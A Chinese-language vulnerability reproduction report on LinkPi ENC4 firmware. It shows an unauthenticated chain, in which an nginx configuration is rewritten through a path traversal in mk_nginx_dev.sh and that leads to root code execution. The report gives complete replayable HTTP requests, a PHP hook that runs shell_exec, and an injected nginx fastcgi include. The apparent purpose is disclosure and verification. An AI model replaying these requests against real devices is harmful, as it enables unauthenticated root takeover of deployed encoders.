# VULN-relay-devmode-nginxconf-rce —— LinkPi ENC4（HI3531DV200）20260930 未认证启用开发者模式 + `mk_nginx_dev.sh` 路径穿越改写 nginx 配置 → root RCE（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4（HiSilicon HI3531DV200，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:e4e803943288a47cfc74af346fc48ebffe11ad0d9fd267d48686d3cf87d7a462`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Conf::updateDeveloperConf()`（`link/ctx/conf.php:341-360`）→ `/link/script/shell/mk_nginx_dev.sh` → `/usr/nginx/conf/web.conf`
- 根因：
  - `/link/webflex/link/relay.php` 未鉴权即派发 `Link\Ctx\<class>::<func>`；`Conf::updateDeveloperConf($param)`（conf.php:343-360）把请求 JSON 原样写入 `/link/script/config/developer.json`，并在 `enable` 为真时 `exec('/link/script/shell/mk_nginx_dev.sh')`。
  - `mk_nginx_dev.sh` 把 `developer.json.current` 直接拼进路径（`/link/script/project/${active_project}/project.json`、`${web_dir}`、`${nginx_include_path}`），不做 `..` 或路径校验：`current="../../../root/usb/<dir>"` 可逃出 `/link/script/project` 指到攻击者自己的 `/root/usb/<dir>`。
  - `project.json` 的 `nginx.root`/`nginx.includeFile` 被拼成 `include <path>;` 写进生成的 server{} 块（`/usr/nginx/conf/script.conf` → 覆盖 `web.conf` → `nginx -s reload`），攻击者上传的 include 文件因此进入 nginx 配置（可设任意 `fastcgi_param SCRIPT_FILENAME`）。
  - php-fpm 以 root 运行（`-R`）；`GET /<hook>.php` 由注入的 fastcgi location 把 `/root/usb/<dir>/w/<hook>.php` 交给 php-fpm 执行 → root RCE。
- 触发：未认证四段链：`/link/relay.php root/createStorageFolder` 建目录 → `/link/upd/uploadStorage.php` 上传 `project.json` / `hook.php` / `x.conf` → 两次 `/link/relay.php conf/updateDeveloperConf`（先 `enable=false` 落盘 `developer.json`，再 `enable=true` 触发 `mk_nginx_dev.sh`）→ `GET /<hook>.php`。
- 可观察现象（实测）：
  - 对照：`GET /dashboard.php` 302 登录；`GET /hook_610fb40f.php` 触发前 404。
  - 未认证 `relay root/createStorageFolder` 与 `/link/upd/uploadStorage.php` 在 `/root/usb/dm_c220ab27/{w,n}` 落地 `project.json`、`hook_610fb40f.php`、`x.conf`（均 200 `success`）。
  - `conf/updateDeveloperConf` 两次调用均返回 200 `保存成功`；只写 `developer.json`（`enable=false`）时 `GET /hook_610fb40f.php` 仍 404（对照），`enable=true` 后 nginx reload。
  - 触发后 `GET /hook_610fb40f.php` 返回 `DEVMODE_RV-5a64131d6620c67911797973|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)`；vendor `/login.php` 不再是 200（`web.conf` 已被 `script.conf` 覆盖，404 `File not found.`）。
- 证据：`evidence/VULN-relay-devmode-nginxconf-rce.pcap`（172 帧，sha256 `8cae37fb1102ae4234c687bddb6d03e2d1eea8131875985d778ae95cc8ce2125`）、`poc/VULN-relay-devmode-nginxconf-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：出厂默认（`/link/webflex/link/relay.php` 无会话检查；php-fpm 以 root 运行；`/root/usb` 与 `/link/script/shell/mk_nginx_dev.sh`、`/link/script/project` 出厂即存在）。触发条件：能访问 Web 端口 80；全链路无需任何凭据/会话。
- 容器复现的前置（见 §3「本轮改动」）：`mk_nginx_dev.sh` 用 `procExists nginx`（`ps -eo comm | grep -w nginx`）决定 reload 还是另起 nginx；本镜像入口用 `/qemu-aarch64-static` 启动 vendor nginx，进程 comm 是 `qemu-aarch64-st`，`procExists nginx` 为假 → 脚本会尝试另起一个 master 并因 :80 已被占用而失败，注入的 `web.conf` 不生效。真机上 nginx 原生运行（comm=nginx），走 `-s reload` 分支。本轮用 `docker exec` 在容器内把 qemu 复制为 `/hostbin/nginx` 并用它重启同一个 vendor nginx 二进制（`/usr/nginx/sbin/nginx.vendor`，comm 变成 `nginx`，二进制/镜像均未改），之后走真机路径。
- 与已交付条目的关系：`VULN-relay-ctx-cmdinj-multi` 是同一未认证 relay 派发器下各方法的 `exec` 命令注入；本条不是命令注入（参数不经 shell），而是 `updateDeveloperConf` 把请求数据写进 `developer.json`、`mk_nginx_dev.sh` 以 `current` 作路径组件（路径穿越）读取攻击者上传的 `project.json`，把攻击者 include 文件写进 nginx server 配置 → 注入 fastcgi location → 执行上传的 PHP。与 `VULN-relay-updaterecordfilesname-traversal-rce`（目录 rename 到 webroot）也不同。
- 辅助步骤 `createStorageFolder` / `uploadStorage.php` 本身只写 `/root/usb`（拒绝 `..`），不单独构成越界；它们是本链的落盘原语。
- 附加影响：`web.conf` 被 `script.conf` 覆盖后 vendor Web UI（/link/webflex）不再提供，直至还原（再调 `updateDeveloperConf` `enable=false` 或重启）。
- 不依赖登录会话/凭据；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc4-20260930.zip`（125,631,032 字节，下载于 2026-12-20，来源
  `http://help.linkpi.cn:5735/upgrade/HI3531DV200/rootfs/rootfs-enc4-20260930.zip`）
  - zip sha256：`6f6cc6eaaab4433c940123fa163f5dbd9e4b950f8c53375d0d5647a9bb530920`
  - `rootfs.ext4` 是 Android sparse ext4 v1.0，sha256 `1a22f33b468f9a899e0994ec95dc1ac4293af7dfaaac36bc81664337cd8ef96d`；
    raw ext4 1,048,576,000 字节 sha256 `da6388fabe1755bf89d4ff5ad96570cb7a2b3d96d97997f2efcf8278a15bdcc5`；
    解包用 `debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4）。
  - 文件核对：`/link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`（与 ENC1/ENC2V2/UVC2 同批
    20260930 一致）；`link/ctx/conf.php` md5 `32755ded0a8eea277b2722957b4c5361`；
    `link/ctx/root.php` md5 `42da8c1a8c7b791b4bd793a8704bc569`；`link/upd/uploadStorage.php` md5
    `616bc6f8fe3dbc76600aa86bbcc74e11` → 本条 Web/脚本层根因原样存在。
  - 本机型 rootfs 无 `/root/.ssh/id_rsa`；root-only 私钥为 `/usr/local/etc/ssh_host_rsa_key`（0600 root）。
- **镜像**：`linkpi-enc4:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - digest：`sha256:e4e803943288a47cfc74af346fc48ebffe11ad0d9fd267d48686d3cf87d7a462`
  - `FROM scratch`，根为厂商 rootfs 解出的原样文件；**ARM aarch64**（glibc 2.29）。厂商 nginx（UPX 加壳）
    与 php-fpm 经 `qemu-aarch64-static`（7.2.22）运行；`/usr/nginx/sbin/nginx` 是 lab shim
    （`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`），vendor 二进制未改保留为
    `nginx.vendor`。启动方式 `docker run -itdP <image>`（只发布 80/tcp）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module 1.2.4、PHP/8.0.28、php-fpm `-R`（root）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid；未启动的 vendor daemon 用 `docker exec` 按 `init.sh`/`app.sh` 的方式临时拉起。

- 本轮改动：无镜像改动；用 docker exec 在容器内把 `/qemu-aarch64-static` 复制为 `/hostbin/nginx`
  （chmod 755），停掉入口起的 nginx master（comm=`qemu-aarch64-st`），再用
  `/hostbin/nginx /usr/nginx/sbin/nginx.vendor -p /usr/nginx` 重启同一个 vendor nginx 二进制
  （comm 变成 `nginx`，等价于真机 nginx 原生运行），之后走 `mk_nginx_dev.sh` 的 `procExists nginx`
  真机分支；vendor 二进制与镜像均未改。`/usr/nginx/sbin/nginx` 的 reload shim 未动，
  `mk_nginx_dev.sh` 的 `nginx -s reload` 仍经 shim 回到 qemu 并向 master 发 HUP。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4_h3v2_20260930 linkpi-enc4:20260930
PORT=$(docker port linkpi_enc4_h3v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec linkpi_enc4_h3v2_20260930 /hostbin/busybox sh -c \
  'cp /qemu-aarch64-static /hostbin/nginx && chmod 755 /hostbin/nginx; kill $(cat /usr/nginx/logs/nginx.pid) 2>/dev/null; sleep 1; rm -f /usr/nginx/logs/nginx.pid'
docker exec -d linkpi_enc4_h3v2_20260930 /hostbin/busybox sh -c '/hostbin/nginx /usr/nginx/sbin/nginx.vendor -p /usr/nginx'
# 等 /login.php 返回 200 且 docker exec ... ps -eo comm 出现 nginx 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-devmode-nginxconf-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-devmode-nginxconf-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /hook_610fb40f.php` | 404 | 16 |
| 30 | `POST /link/relay.php` | 200 | 70 |
| 44 | `POST /link/relay.php` | 200 | 70 |
| 58 | `POST /link/relay.php` | 200 | 70 |
| 72 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 86 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 100 | `POST /link/upd/uploadStorage.php` | 200 | 70 |
| 114 | `POST /link/relay.php` | 200 | 70 |
| 127 | `GET /hook_610fb40f.php` | 404 | 16 |
| 140 | `POST /link/relay.php` | 200 | 70 |
| 153 | `GET /hook_610fb40f.php` | 200 | 107 |
| 165 | `GET /login.php` | 404 | 16 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=04dc0af9db9576fbca0f9f45ae03adc4; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /hook_610fb40f.php` → 404

```http
GET /hook_610fb40f.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.

```

### 第 3 步：准备：未认证 `POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/dm_c220ab27`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "dm_c220ab27"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=58950e5f556a6303159510559a6e5b76; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：准备：同上建子目录 `w`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_c220ab27", "name": "w"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=f88f7b95c259b3cf37ed00a594653220; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 5 步：准备：同上建子目录 `n`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_c220ab27", "name": "n"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=a429beddeb76951adb735028e4dbfa70; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 6 步：准备：未认证 `POST /link/upd/uploadStorage.php` 上传 `project.json`（multipart 原文，`web.root=w`、`nginx.root=n`、`nginx.includeFile=x.conf`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 420
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe23171a1403550851
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close

------vulprobe23171a1403550851
Content-Disposition: form-data; name="path"

dm_c220ab27
------vulprobe23171a1403550851
Content-Disposition: form-data; name="file"; filename="project.json"
Content-Type: application/octet-stream

{"projectName": "dmprobe", "config": {"root": "c"}, "web": {"root": "w", "entryPage": "index.php"}, "nginx": {"root": "n", "includeFile": "x.conf"}}
------vulprobe23171a1403550851--

```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=3589289b91728be58d4a17c517f36b6c; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 7 步：准备：上传 `hook_610fb40f.php`（回显 nonce 与 `id`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 384
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobee11aaaad8ea43756
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close

------vulprobee11aaaad8ea43756
Content-Disposition: form-data; name="path"

dm_c220ab27/w
------vulprobee11aaaad8ea43756
Content-Disposition: form-data; name="file"; filename="hook_610fb40f.php"
Content-Type: application/octet-stream

<?php echo "DEVMODE_RV-5a64131d6620c67911797973|REMOTE=".$_SERVER["REMOTE_ADDR"]."|".shell_exec("id"); ?>
------vulprobee11aaaad8ea43756--

```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=184f995b80149ae0d4d76cd51ecc0806; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 8 步：准备：上传 `x.conf`（nginx include：`location = /hook_610fb40f.php` + `fastcgi_param SCRIPT_FILENAME /root/usb/dm_c220ab27/w/hook_610fb40f.php`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 789
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobed4fc29e6baa9020d
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close

------vulprobed4fc29e6baa9020d
Content-Disposition: form-data; name="path"

dm_c220ab27/n
------vulprobed4fc29e6baa9020d
Content-Disposition: form-data; name="file"; filename="x.conf"
Content-Type: application/octet-stream

location = /hook_610fb40f.php {
    fastcgi_pass 127.0.0.1:9000;
    fastcgi_param SCRIPT_FILENAME /root/usb/dm_c220ab27/w/hook_610fb40f.php;
    fastcgi_param REQUEST_METHOD $request_method;
    fastcgi_param QUERY_STRING $query_string;
    fastcgi_param CONTENT_TYPE $content_type;
    fastcgi_param CONTENT_LENGTH $content_length;
    fastcgi_param REQUEST_URI $request_uri;
    fastcgi_param SERVER_PROTOCOL $server_protocol;
    fastcgi_param GATEWAY_INTERFACE CGI/1.1;
    fastcgi_param REMOTE_ADDR $remote_addr;
}

------vulprobed4fc29e6baa9020d--

```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=9552631ac8953e2fad463a8914384aca; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 9 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=false`：把 `current=../../../root/usb/dm_c220ab27` 写进 `/link/script/config/developer.json`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 106
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_c220ab27", "enable": false}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=a2102ebc1fd2e12b7397385c91906de9; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 10 步：对照：只写 `developer.json` 后 `GET /hook_610fb40f.php` 仍 404

```http
GET /hook_610fb40f.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.

```

### 第 11 步：触发 2：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=true`：`mk_nginx_dev.sh` 以 `current` 为路径组件读 `/root/usb/dm_c220ab27/project.json`，把 `include .../n/x.conf` 写进 `web.conf` 并 reload nginx

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 105
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_c220ab27", "enable": true}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=1013c3964981bb3ec3a6f6cca79f5cb9; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 12 步：读回：`GET /hook_610fb40f.php` → 200，`DEVMODE_<nonce>|REMOTE=…|uid=0(root)…`（注入的 fastcgi location 执行上传的 PHP）

```http
GET /hook_610fb40f.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

DEVMODE_RV-5a64131d6620c67911797973|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)

```

### 第 13 步：对照：触发后 `GET /login.php` 不再是 200（vendor `web.conf` 已被 `script.conf` 覆盖）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5a64131d6620c67911797973
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.

```

## 5. 判定依据（证据）

- `evidence/VULN-relay-devmode-nginxconf-rce.pcap`：**172 帧**；sha256 `8cae37fb1102ae4234c687bddb6d03e2d1eea8131875985d778ae95cc8ce2125`
- nonce：`RV-5a64131d6620c67911797973`（MANIFEST 同名；PCAP 原始字节出现 **15** 次 = 13 个带 `X-Repro-Nonce` 的请求头 + 上传的 hook PHP 源码里 1 次 + 读回响应体 `DEVMODE_<nonce>` 里 1 次）
- 抓包：iface `lo0`，filter `tcp port 58018`（宿主发布端口）；时间窗 2026-12-20T03:44:51Z – 2026-12-20T03:44:55Z；`evidence/MAP.tsv` 已登记
- HTTP 摘要（`tshark -Y http`）：请求 13 条（帧 5/17/30/44/58/72/86/100/114/127/140/153/165）；
  响应 13 条（帧 7(302)/19(404)/33(200)/47(200)/61(200)/75(200)/89(200)/103(200)/117(200)/129(404)/143(200)/155(200)/167(404)）
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /hook_610fb40f.php -> 404 before trigger: HTTP 404` |
| PASS | `setup: relay root/createStorageFolder created /root/usb/dm_c220ab27/{w,n} unauthenticated: HTTP 200 /dm_c220ab27:success,dm_c220ab27/w:success,dm_c220ab27/n:success` |
| PASS | `setup: /link/upd/uploadStorage.php stored project.json + hook php + nginx include conf: HTTP 200 dm_c220ab27/project.json:success,dm_c220ab27/w/hook_610fb40f.php:success,dm_c220ab27/n/x.conf:success` |
| PASS | `trigger-1: relay conf/updateDeveloperConf persisted developer.json (enable=false): HTTP 200 status='success' msg='保存成功'` |
| PASS | `control: GET /hook_610fb40f.php still 404 after developer.json write (enable=false): HTTP 404` |
| PASS | `trigger-2: relay conf/updateDeveloperConf enable=true ran mk_nginx_dev.sh: HTTP 200 status='success' msg='保存成功'` |
| PASS | `readback: GET /hook_610fb40f.php -> 200, uploaded PHP executed as root via injected nginx fastcgi location: HTTP 200 body[:120]='DEVMODE_RV-5a64131d6620c67911797973\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `control: GET /login.php after trigger -> no longer 200 (vendor web.conf replaced): HTTP 404` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PHP
  `REMOTE_ADDR` 回显证明（192.168.65.1，非回环）。
- 读回体与本次 nonce 一致（`DEVMODE_RV-5a64131d6620c67911797973`），即该响应来自本次运行的
  被注入 fastcgi location 执行的 PHP；无效 nonce 的请求不会产生该回显。

## 6. 对照与判定标准

见 §5 检查项表：对照组（未登录 302、触发前 hook 404、只写 `developer.json` 而不 enable 时仍 404）
+ 触发（`enable=true` 后 hook 200 且回显本次 nonce 与 `uid=0(root)`）。HTTP 200 不单独作为成功依据，
须有业务体内容（`DEVMODE_<nonce>|...|uid=0(root)`）。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后 `web.conf` 是否被 `mk_nginx_dev.sh` 重新生成/保留未测。
- `project.json` 其它字段（`web.port` 改监听端口、`config.root` 指向别处）的进一步影响未逐项评估。
- `developer.json.current` 指向非 `/root/usb` 目录（不依赖上传）的利用变体未测。
- **扩展检索**：本轮是跨机型补齐已交付条目的轮次，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同根因已交付机型（aarch64：ENC2V2 SS528）：`/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
- 同根因已交付机型（ARM32：UVC2）：`/Users/xuan/SEC/chat/linkpi_uvc2_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
- 固件内文件：`/link/webflex/link/ctx/conf.php`（341-360）、`/link/script/shell/mk_nginx_dev.sh`、`/link/webflex/link/upd/uploadStorage.php`、`/link/webflex/link/ctx/root.php`（`createStorageFolder`）
- 同源交付（relay 未认证派发器）：`/Users/xuan/SEC/chat/linkpi_enc4_hi3531dv200_20260930/REPORT-VULN-relay-ctx-cmdinj-multi.md`
